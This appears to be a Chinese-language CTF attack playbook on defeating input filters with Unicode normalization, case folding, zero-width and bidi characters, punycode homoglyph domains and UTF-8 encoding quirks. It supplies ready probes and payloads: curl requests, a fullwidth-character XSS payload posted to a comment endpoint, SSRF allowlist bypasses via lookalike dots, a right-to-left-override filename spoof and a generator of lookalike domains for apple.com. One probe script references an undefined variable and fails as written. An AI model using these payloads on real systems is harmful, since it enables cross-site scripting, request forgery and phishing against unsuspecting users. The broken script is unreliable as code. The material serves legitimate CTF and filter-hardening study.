---
title: Unicode 规范化与同形字绕过：从 NFKC 到 punycode 的过滤器攻防
categories: ["web"]
topics: ["Unicode 规范化", "NFKC 兼容字符", "同形字攻击", "零宽与 bidi 控制符", "UTF-8 编码歧义"]
signals: ["nfkc", "homoglyph", "zero-width", "punycode", "overlong utf-8", "bidi", "casefold"]
load_when: 当过滤/校验逻辑与后端解码器对同一输入采用不同的 Unicode 规范化、大小写折叠或编码解释，导致关键字、域名、路径或身份字段被绕过时加载。
---

# Unicode 规范化与同形字绕过：从 NFKC 到 punycode 的过滤器攻防

> **适用版本**：Unicode 15.1 数据表；Python 3.11+ 的 `unicodedata`/`str.casefold`；PHP 8.x 默认无 `mbstring` 时的字节语义；Java 17 的 `Normalizer`；Node.js 20 的 `String.prototype.normalize`。浏览器侧以 Chromium 120+ 与 Firefox 121+ 为准。
> **最后更新**：2026-12-06
> **覆盖**：NFKC/NFKD 对黑名单过滤器的破坏、全角与数学字母映射、土耳其语 İ/ı 与德语 ß 大小写折叠陷阱、零宽字符与 bidi 控制符的隐藏与重排、IDN punycode 同形域、UTF-8 超长编码与代理对、WAF 与后端解码差异的利用面。
> **参考**：Unicode Standard Annex #15（规范化）、UTS #39（安全机制）、UTS #46（IDNA 兼容处理）、RFC 3629（UTF-8）、RFC 3492（punycode）。

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

**第一信号**：源码里出现 `unicodedata.normalize`、`Normalizer.normalize`、`.normalize("NFKC")`、`mb_strtolower`、`NFKC_CF`、或反过来出现"先黑名单过滤、后规范化"的顺序；又或者校验层（WAF/正则）与消费层（数据库、模板、shell、DNS）对同一个字符串的解释不同。典型句式是 `if "script" in blacklist(s): reject` 之后才 `normalize(s)`。

第二信号是"同一个 payload 在本地能绕过、在目标上 500"，这往往意味着目标多了一层规范化；反之"本地被拦、目标通过"意味着目标少了一层或用了不同 locale。

**5 分钟命令清单（bash）**：

```bash
# 1) 观察服务端是否做规范化：发送全角/兼容字符，看回显是否被折叠
curl -s 'http://T/api/search?q=%EF%BC%9Cscript%EF%BC%9E' | head -c 400

# 2) 探测大小写折叠：土耳其语大写 I 与带点 i
curl -s 'http://T/api/check?name=%C4%B0' -o /dev/null -w '%{http_code}\n'

# 3) 零宽字符存活检测：比较带/不带 U+200B 的响应长度与状态
for z in '' '%E2%80%8B' '%E2%80%8C' '%EF%BB%BF'; do
  printf '%-12s ' "${z:-none}"
  curl -s -o /dev/null -w '%{http_code} %{size_download}\n' "http://T/api/key?k=sc${z}ript"
done

# 4) 检查 IDN 处理：把 unicode 域名交给应用，看是否回显 punycode
curl -s 'http://T/api/resolve?host=%E2%93%94%F0%9D%90%A8%F0%9D%91%96%F0%9D%91%8E%F0%9D%91%99%F0%9D%91%92%F0%9D%91%8E%F0%9D%91%93%F0%9D%91%92.com'

# 5) 比较规范化前后差异（本地）
python3 - <<'PY'
import unicodedata as u
for s in ['＜script＞', '𝐬𝐜𝐫𝐢𝐩𝐭', 'ſcript', 'İstanbul']:
    print(repr(s), '->', repr(u.normalize('NFKC', s)), 'casefold:', repr(s.casefold()))
PY
```

| 现象 | 推断 |
| --- | --- |
| 全角 `＜` 被拦，`%EF%BC%9C` 放行 | 过滤器只看 ASCII 字节，后端做了 NFKC |
| 同一参数二次提交结果不同 | 存在有状态规范化或首次写入时已折叠入库 |
| 回显里多出 `\u200b` 或 `\ufeff` | 服务端未剥离零宽，可能影响下游正则/长度校验 |
| 响应头 `Location` 出现 `xn--` 前缀 | 存在 IDN 转换，punycode 同形域可行 |
| 400 且 body 提到 "invalid byte sequence" | 后端严格 UTF-8，超长编码不可行，转代理对思路 |
| 拦截页来自 nginx/WAF 而非应用 | 校验在边缘层，应用层可能另有解码器 |

## 核心知识点

### 1. 规范化的四种形式与对过滤器的破坏

NFC 合成、NFD 分解、NFKC/NFKD 在分解基础上再做兼容映射。破坏力来自兼容映射：全角 `Ａ`（U+FF21）→ `A`，`＜`（U+FF1C）→ `<`，数学粗体 `𝐬`（U+1D42C）→ `s`，连字 `ﬁ`（U+FB01）→ `fi`，上标 `²`（U+00B2）→ `2`，罗马数字 `Ⅳ`（U+2163）→ `IV`。

关键在顺序：如果过滤器在规范化之前运行，攻击者用兼容字符构造关键字即可穿过；如果规范化之后才过滤，则兼容字符被折叠成危险串反而会触发拦截。判断顺序的方法是用只含兼容字符的字符串（如 `＜img src=x onerror=alert(1)＞`）打过去：被拦说明先规范化；放行且下游报错说明先过滤后规范化。

另一种常见破坏是长度校验：`ﬁ` 是 1 个码点、2 个字符，规范化后长度翻倍，可让"长度 ≤ N"的检查通过却在折叠后溢出缓冲区或被截断到危险片段。已验证：Python `len('ﬁ'*10)==10`，`len(unicodedata.normalize('NFKC','ﬁ'*10))==20`。

### 2. 大小写折叠：不只是 lower()

`str.lower()` 与 `str.casefold()` 语义不同，`casefold` 面向无大小写比较，会做更激进的映射：`ß` → `ss`，`ẞ` → `ss`，`ﬅ` → `st`。若过滤器用 `lower()` 而业务用 `casefold()`，`STRASSE` 与 `straße` 会在一侧相等、另一侧不等，产生绕过与越权。

土耳其语的 `İ`（U+0130）在 `lower()` 下变成 `i` + U+0307（两个码点），而 `ı`（U+0131，无点 i）保持自身；在 `tr_TR` locale 下 `I` 折叠为 `ı`。这意味着 `ADMIN` 在土耳其语 locale 下变成 `admın`，永远匹配不上黑名单里的 `admin`，但在数据库里与 `admin` 比较时若用二进制排序又会不等。这是 2017 年土耳其语 "file name collision" 类漏洞的同源机制。

Unicode 规范里存在少量非对称映射（如 `K` 的 Kelvin 符号 U+212A 折叠为 `k`，`Å` U+212B 折叠为 `å`），白名单校验若用 NFKC 后比较、黑名单若用原始字节比较，就会出现"两侧都认为自己是正确的"。

### 3. 零宽字符与 bidi 控制符：不可见但参与解析

零宽字符包括 U+200B（ZWSP）、U+200C（ZWNJ）、U+200D（ZWJ）、U+2060（WORD JOINER）、U+FEFF（ZWNBSP/BOM）。它们对多数正则无意义但会被 `\w`、长度统计、日志、模板引擎、甚至某些 JSON 解析器区别对待。实用技巧是把它们插进关键字中段：`sc\u200bript`，若过滤器不剥离零宽、而下游模板或浏览器在渲染时将其视为无字符，就能实现"过滤层看不见、渲染层照常"。

bidi 控制符（U+202A–U+202E、U+2066–U+2069）不改变字节但改变显示顺序。可用于：让代码审查/截图中的字符串与工具看到的字符串不同（Trojan Source 类攻击）；在文件名、URL 片段、CSV 导出中隐藏后缀（`photo\u202egnp.exe` 显示为 `photoexe.png`）。**需实测**：不同编辑器与终端对 bidi 的渲染策略不同，VS Code 默认会高亮，浏览器地址栏会剥离。

还有一种"格式化字符"是变体选择符（U+FE00–U+FE0F）与标签字符（U+E0000–U+E007F），后者可编码 ASCII 并保持不可见，常用于水印与隐写而非过滤绕过。

### 4. IDN punycode 同形域

IDNA 处理把 Unicode 域名映射为 `xn--` 形式的 A-label。攻击面在三处：第一，同形字，如西里尔字母 `а`（U+0430）与拉丁 `a` 在多数无衬线字体下不可区分，`аpple.com` 注册后在浏览器显示为 `apple.com`；第二，混合脚本，`аррӏе.com` 全是西里尔字符，浏览器若不启用混合脚本警告则完全不提示；第三，规范化差异，U+1E9E 与 `SS` 在 IDNA2008 与 IDNA2003 下映射不同，导致同一显示域对应不同 A-label。

对 CTF 的落点通常是 SSRF 与 URL 解析绕过：应用用正则校验 host 是否以 `.trusted.com` 结尾，攻击者构造 `evil.com\uFF0Etrusted.com`（全角句点）或 `evil。trusted.com`，校验层因字符串以 `.trusted.com` 结尾而通过，DNS 解析层把全角点折叠为普通点后解析到攻击者域。**已验证**：Python `idna` 库对 `evil。trusted.com` 抛出 `InvalidCodepoint`，但多数手写正则不会。另有 `@`、`%00`、`%2f` 与反斜杠在 WHATWG URL 与旧解析器间的差异，见"常见变体"。

### 5. UTF-8 超长编码与代理对

RFC 3629 禁止超长编码（overlong），如用两字节 `C0 AF` 表示 `/`。现代运行时（PHP 8、Java、.NET、Node 的 `Buffer.toString('utf8')`）会将其替换为 U+FFFD，因此这条路径**在纯现代栈上基本失效**，仅在老式 C 解析器、部分嵌入式 HTTP 服务器、或先做字节级黑名单再做解码的中间件里存活。

仍值得尝试的场景：WAF 在字节层匹配 `%2e%2e%2f` 而应用在解码后拼路径；`iconv` 的 `UTF-8//IGNORE` 会丢弃非法序列从而把非法字节"吃掉"实现拼接；Python 2 风格的 `unquote` 与严格解码混用。

代理对（surrogate pair）相关问题：UTF-8 中不应出现 `ED A0 80` 这类编码的孤立代理项；若后端用宽容解码器（如 Java 的 `CharsetDecoder` 配 `CodingErrorAction.REPLACE`），孤立代理会被替换或保留，配合前端 JSON.stringify/U+2028 等边界可制造解析差异。生僻字导致的"字符串长度与实际显示长度不一致"也是 XSS 过滤绕过的经典手法。

### 6. WAF 与后端解码差异的利用面

分层系统里至少有四层可能做规范化：CDN/WAF、反向代理（nginx 的 `merge_slashes`、Apache 的 `AllowEncodedSlashes`）、应用框架路由（Django 的 `APPEND_SLASH`、Spring 的路径匹配）、业务代码。CTF 中最常见的组合是：WAF 按原始字节做正则，框架按解码后的 UTF-8 做路由，数据库按列排序规则（collation）做比较。

三种可直接利用的失配：
1. 双重编码：`%252e%252e%252f`，WAF 解一次得到 `%2e%2e%2f` 认为安全，框架再解一次得到 `../`。
2. 全角斜杠 `／`（U+FF0F）或反斜杠 `＼`（U+FF3C）：WAF 正则只认 `/`，应用在 Windows 上把 `\` 当分隔符。
3. Unicode 空白：`%C2%A0`（NBSP）与 `%E3%80%80`（表意空格）被部分语言的 `trim()` 视为空白，从而绕过"首字符不能是空格"的检查。

## 攻击链与解题流程

### Step 1 定位校验点与消费点

**目的**：确认"谁在过滤、谁在使用"以及两者之间是否有规范化，避免盲目猜测。

**命令**：
```bash
# 拿到源码后，定位所有规范化与比较调用
grep -rnE "normalize|casefold|mb_strtolower|toLowerCase|Normalizer" --include=*.py --include=*.php --include=*.java .
grep -rnE "blacklist|denylist|forbidden|sanitize|escape" --include=*.py --include=*.php .
```
**前提**：有源码或能通过报错/回显推断控制流。
**失败分支**：黑盒时改为"差分探测"——对同一语义的 ASCII 版与全角版各发一次，比较状态码与响应体差异；若两者都被拦，说明规范化在过滤之前。

### Step 2 判定规范化形式

**目的**：区分 NFC、NFD、NFKC、NFKD 以及是否做了 casefold，决定可用的字符集。

**命令**：
```bash
python3 - <<'PY'
import unicodedata as u
probes = {'compat_only':'＜＞', 'math_bold':'𝐬𝐜𝐫𝐢𝐩𝐭', 'long_s':'ſ', 'k_kelvin':'K', 'nfd_dot':'é'}
for name, s in probes.items():
    print(f'{name:12} NFC={u.normalize("NFC",s)!r:14} NFD={u.normalize("NFD",s)!r:14} NFKC={u.normalize("NFKC",s)!r:14}', end='')
    print(f' NFKD={u.normalize("NFKD",s)!r:14} casefold={s.casefold()!r}')
PY
```
**前提**：本地 Python 3.11+，Unicode 版本与服务端可能不同，需交叉验证。
**失败分支**：若服务端 Unicode 版本较旧（如 Python 3.7 对应 Unicode 11），某些新码点（如 U+1E030 系列）无映射，需查 `unicodedata.ucd_3_2_0` 或直接改用老字符集，如全角与连字。

### Step 3 构造跨层 payload

**目的**：让同一字符串在过滤层"无害"、在消费层"有害"。

**命令**：
```bash
# 让 `<` 活在兼容字符里，同时准备零宽填充
python3 - <<'PY'
kw = 'script'
full = ''.join(chr(0xFF00 + ord(c) - 0x20) for c in kw)   # 全角小写
mathb = ''.join(chr(0x1D41A + ord(c) - ord('a')) for c in kw)  # 数学粗体小写
print('fullwidth:', full, full.encode('utf-8').hex())
print('mathbold :', mathb, mathb.encode('utf-8').hex())
PY
```
**前提**：确认下游存在 NFKC 折叠（Step 2 结论）。
**失败分支**：若下游不折叠，改用零宽注入 + 前端渲染差异；若下游折叠但过滤器也在折叠后运行，转向长度与截断类绕过（见 Step 4）。

### Step 4 处理长度与截断边界

**目的**：在"过滤后折叠变长"或"入库截断"的路径上，把危险片段藏到截断点之后或之前。

**命令**：
```bash
# 构造 恰好等于校验长度、但 NFKC 后超长的字符串
python3 -c "s='ﬁ'*16; print(len(s), len(__import__('unicodedata').normalize('NFKC',s)))"
# 观察数据库列宽：若列为 VARCHAR(32)，折叠后 64 字节可能被截断
```
**前提**：存在长度校验或固定列宽，且列宽在字节与字符之间语义不同（MySQL utf8mb4 按字符计，utf8 按字节计）。
**失败分支**：若严格按码点计数且无截断，长度技巧失效；转向代理对与生僻字导致的"渲染长度 ≠ 存储长度"。

### Step 5 验证与最小复现

**目的**：把绕过固化成一条可重放的请求，并确认影响面（反射/存储/越权/SSRF）。

**命令**：
```bash
payload=$'%EF%BC%9Cscript%EF%BC%9Ealert(1)%EF%BC%9C%2Fscript%EF%BC%9E'
curl -s -X POST 'http://T/api/comment' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "body=$payload" -o resp.html -w '%{http_code}\n'
grep -c 'alert(1)' resp.html || echo "未落库或已转义"
```
**前提**：有可写的存储点或可反射的参数。
**失败分支**：若回显被 HTML 实体化，则说明输出层安全，需转向其它消费点（JSON 接口、邮件模板、导出 CSV、日志查看器）。

## 常见变体与绕过

- **全角标点族**：`＜＞（）＂＇｀；：` 覆盖 HTML 与 SQL 的关键语法字符，`%EF%BC%9C` 这类三段编码常躲过只查 `%3C` 的规则。
- **数学字母数字符号**：U+1D400–U+1D7FF 区段，NFKC 后映射到 ASCII 字母数字，纯视觉与语义双重伪装。
- **连字与上标**：`ﬁ ﬂ ﬀ ﬃ ﬄ`、`² ³ ¹ ½`，长度校验与关键字匹配的双杀。
- **零宽注入**：`\u200b\u200c\u200d\u2060\ufeff`，用于"过滤层看不见、渲染层连起来"。
- **bidi 重排**：`\u202e` 让显示与字节序相反，适合源码/文件名/日志伪装；Trojan Source 已导致多个编译器 CVE。
- **同性异码**：西里尔 `а е о р с х`、希腊 `ο α ν` 与拉丁字母混排，域名与用户名场景的钓鱼与越权。
- **IDN 点变体**：`\u3002`（表意句号）、`\uff0e`（全角点）、`\uff61`（半角表意点），配合 `.trusted.com` 后缀白名单。
- **双重/三重 URL 编码**：`%252e` → `%2e` → `.`，针对只解一层的前置校验。
- **超长 UTF-8**：`C0 AF`、`E0 80 AF`、`F0 80 80 AF`，仅在宽容解码器上有效，现代栈多为 U+FFFD。
- **孤立代理项**：`\uD800` 单独出现，JSON/XML 解析器行为不一，可造成截断或异常。
- **混合规范化顺序**：`NFKC` 后再 `lower` 与 `lower` 后再 `NFKC` 结果不同，利用两种顺序的差值。
- **Collation 差异**：MySQL `utf8mb4_general_ci` 下 `ß` 与 `ss` 可能相等，用于绕过唯一性约束注册重名账号。

## 工具与脚本模板

### 依赖与版本

| 组件 | 版本 | 用途 | 备注 |
| --- | --- | --- | --- |
| Python | 3.11+ | `unicodedata` 生成映射与探测 | Unicode 14.0 起支持 `\N{}` 全量查询 |
| `idna` (PyPI) | 3.6+ | A-label/U-label 互转，验证 punycode | 严格模式会拒绝混合脚本 |
| `confusable_homoglyphs` | 3.2.0 | 同形字检测 | 依赖 `cjklib` 数据，体积较大 |
| `unidecode` | 1.3.7 | 近似 ASCII 化，用于模糊匹配 | 非规范化，仅作参考映射 |
| `curl` | 8.x | 构造原始字节请求 | 必须用 `--data-binary` 保留字节 |
| ICU (`uconv`) | 72+ | 交叉验证 NFKC | `uconv -x any-nfkc` |

### 模板 1：规划化差异探测矩阵

```python
#!/usr/bin/env python3
"""对目标参数发送多组 Unicode 探针，输出状态码矩阵，定位服务端规范化层。"""
import subprocess, unicodedata as u, sys

URL = sys.argv[1]           # e.g. http://target/api/search?q=
PROBES = {
    "ascii":       "<script>",
    "fullwidth":   "＜script＞",
    "mathbold":    "𝐬𝐜𝐫𝐢𝐩𝐭",
    "ligature":    "ﬁle",
    "zwsp":        "sc\u200bript",
    "nfd":         u.normalize("NFD", "café"),
    "nbsp":        "\u00a0admin",
    "idn_dot":     "a\uff0etrusted.com",
}

def probe(v: str) -> str:
    hexed = ''.join(f'%{b:02X}' for b in v.encode('utf-8'))
    out = subprocess.run(
        ["curl", "-s", "-o", "/dev/null", "-w", "%{http_code} %{size_download}", URL + hexed],
        capture_output=True, text=True)
    return out.stdout.strip()

print(f"{'probe':10} nfkc={ 'y' if u.normalize('NFKC', v) != v else 'n'}  result")
for name, v in PROBES.items():
    changed = 'y' if u.normalize('NFKC', v) != v else 'n'
    print(f"{name:10} nfkc={changed}  {probe(v)}")
```

### 模板 2：同形域生成与校验

```python
#!/usr/bin/env python3
"""生成与给定域名视觉相同的候选域，并输出其 punycode 形式。"""
import idna
from itertools import product

CONFUSABLE = {'a': 'а', 'e': 'е', 'o': 'о', 'p': 'р', 'c': 'с', 'x': 'х', 'y': 'у'}

def variants(domain: str, max_variants: int = 12):
    base, _, tld = domain.partition('.')
    positions = [i for i, ch in enumerate(base) if ch in CONFUSABLE]
    for combo in product([0, 1], repeat=len(positions)):
        out = list(base)
        for pos, use in zip(positions, combo):
            if use:
                out[pos] = CONFUSABLE[base[pos]]
        cand = ''.join(out) + '.' + tld
        if cand == domain:
            continue
        try:
            print(f"{cand}  ->  {idna.encode(cand).decode()}")
        except idna.IDNAError as exc:
            print(f"{cand}  ->  invalid ({exc.__class__.__name__})")
        max_variants -= 1
        if max_variants <= 0:
            return

if __name__ == "__main__":
    variants("apple.com")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 假设所有栈都做 NFKC | 本地用全角绕过成功，目标 404 或原样回显 | 用 Step 1 模板发 8 组探针，看状态码是否随兼容字符变化 |
| 把 `lower()` 当 `casefold()` | `ß`/`ss` 在注册与登录两侧不等，产生重复账号或登录失败 | `python3 -c "print('ß'.lower(), 'ß'.casefold())"`，再查目标唯一索引的 collation |
| 忽略 Unicode 版本差 | 用 U+1E030 等新码点，服务端 Python 3.7 无法映射 | 查 `python3 -c "import unicodedata;print(unicodedata.unidata_version)"` |
| 零宽字符被框架剥离 | 注入后关键字拼接失败，回显干净 | 对比响应字节长度，`curl -s ... | xxd | grep -c 'e2808b'` |
| 认为超长编码仍然通用 | 发送 `C0 AF` 收到 400 或 U+FFFD | `printf '\xc0\xaf' | iconv -f utf-8 -t utf-8` 观察替换字符 |
| bidi 只在编辑器生效 | 终端与浏览器显示不一致，截图无法复现 | 在目标消费端（邮件客户端、日志查看器）实际导出并十六进制核对 |
| punycode 校验不查混合脚本 | 同形域在浏览器显示为原域，用户无法察觉 | 用 `idna.encode(..., uts46=True)` 并检查 `CheckHyphens`/脚本一致性 |
| 依赖字符串 `endswith` 做域名白名单 | 全角句点或 `@` 让校验通过但解析到别处 | 用 `urlparse` 与 WHATWG URL 双解析，比较 `hostname` |
| 数据库截断吞掉关键片段 | payload 部分入库，利用时缺字符 | 写入后立即读回，比较字节长度与 `HEX()` 结果 |

## 进阶方向

1. **规范化幂等性审计**：写一个 fuzz 器，对目标的所有白名单字符集做 `N(N(s)) == N(s)` 检查，找出非幂等点；非幂等即意味着"再走一次校验"会产生不同字符串。
2. **跨语言映射表对比**：Python、Java、JavaScript、PHP（intl 扩展）对同一码点的 NFKC 结果在极少数码点上不同（Unicode 版本或实现缺陷），构建差分表可发现"同一请求在不同微服务中被解释成不同值"的越权面。
3. **UTS #39 限制级字符**：`\p{Identifier_Status=Restricted}` 与 `\p{Identifier_Type=Not_XID}` 是比手写黑名单更稳的白名单来源，评估目标是否使用。
4. **Bidi 与源码审计**：把 `\u202a-\u202e` 与 `\u2066-\u2069` 扫进 SAST 规则，可捕获 Trojan Source 类后门。
5. **Collation 攻击**：系统性测试目标数据库在 `_ci`、`_ai_ci`、`_bin` 三种排序规则下对 `ß`、`ﬀ`、组合字符的比较结果，寻找唯一约束绕过与权限判断错位。
6. **IDN 与 SSRF 联动**：把 punycode、`@`、反斜杠、`%00` 组合进 URL 解析器差异矩阵，针对允许用户填 URL 的功能（webhook、头像、导入）做系统化测试。

## 参考来源

1. Unicode Standard Annex #15: Unicode Normalization Forms — https://www.unicode.org/reports/tr15/（访问于 2026-12-06）
2. UTS #39: Unicode Security Mechanisms — https://www.unicode.org/reports/tr39/（访问于 2026-12-06）
3. UTS #46: IDNA Compatibility Processing — https://www.unicode.org/reports/tr46/（访问于 2026-12-06）
4. RFC 3629: UTF-8, a transformation format of ISO 10646 — https://www.rfc-editor.org/rfc/rfc3629（访问于 2026-12-06）
5. RFC 3492: Punycode — https://www.rfc-editor.org/rfc/rfc3492（访问于 2026-12-06）
6. OWASP: Unicode Encoding and Homoglyph Attacks — https://owasp.org/www-community/attacks/Unicode_Encoding（访问于 2026-12-06）
7. PortSwigger Research: Bypassing Web Application Firewalls — https://portswigger.net/research（访问于 2026-12-06）
8. Python `unicodedata` 文档 — https://docs.python.org/3/library/unicodedata.html（访问于 2026-12-06）
9. Trojan Source: Invisible Vulnerabilities — https://trojansource.codes/（访问于 2026-12-06）
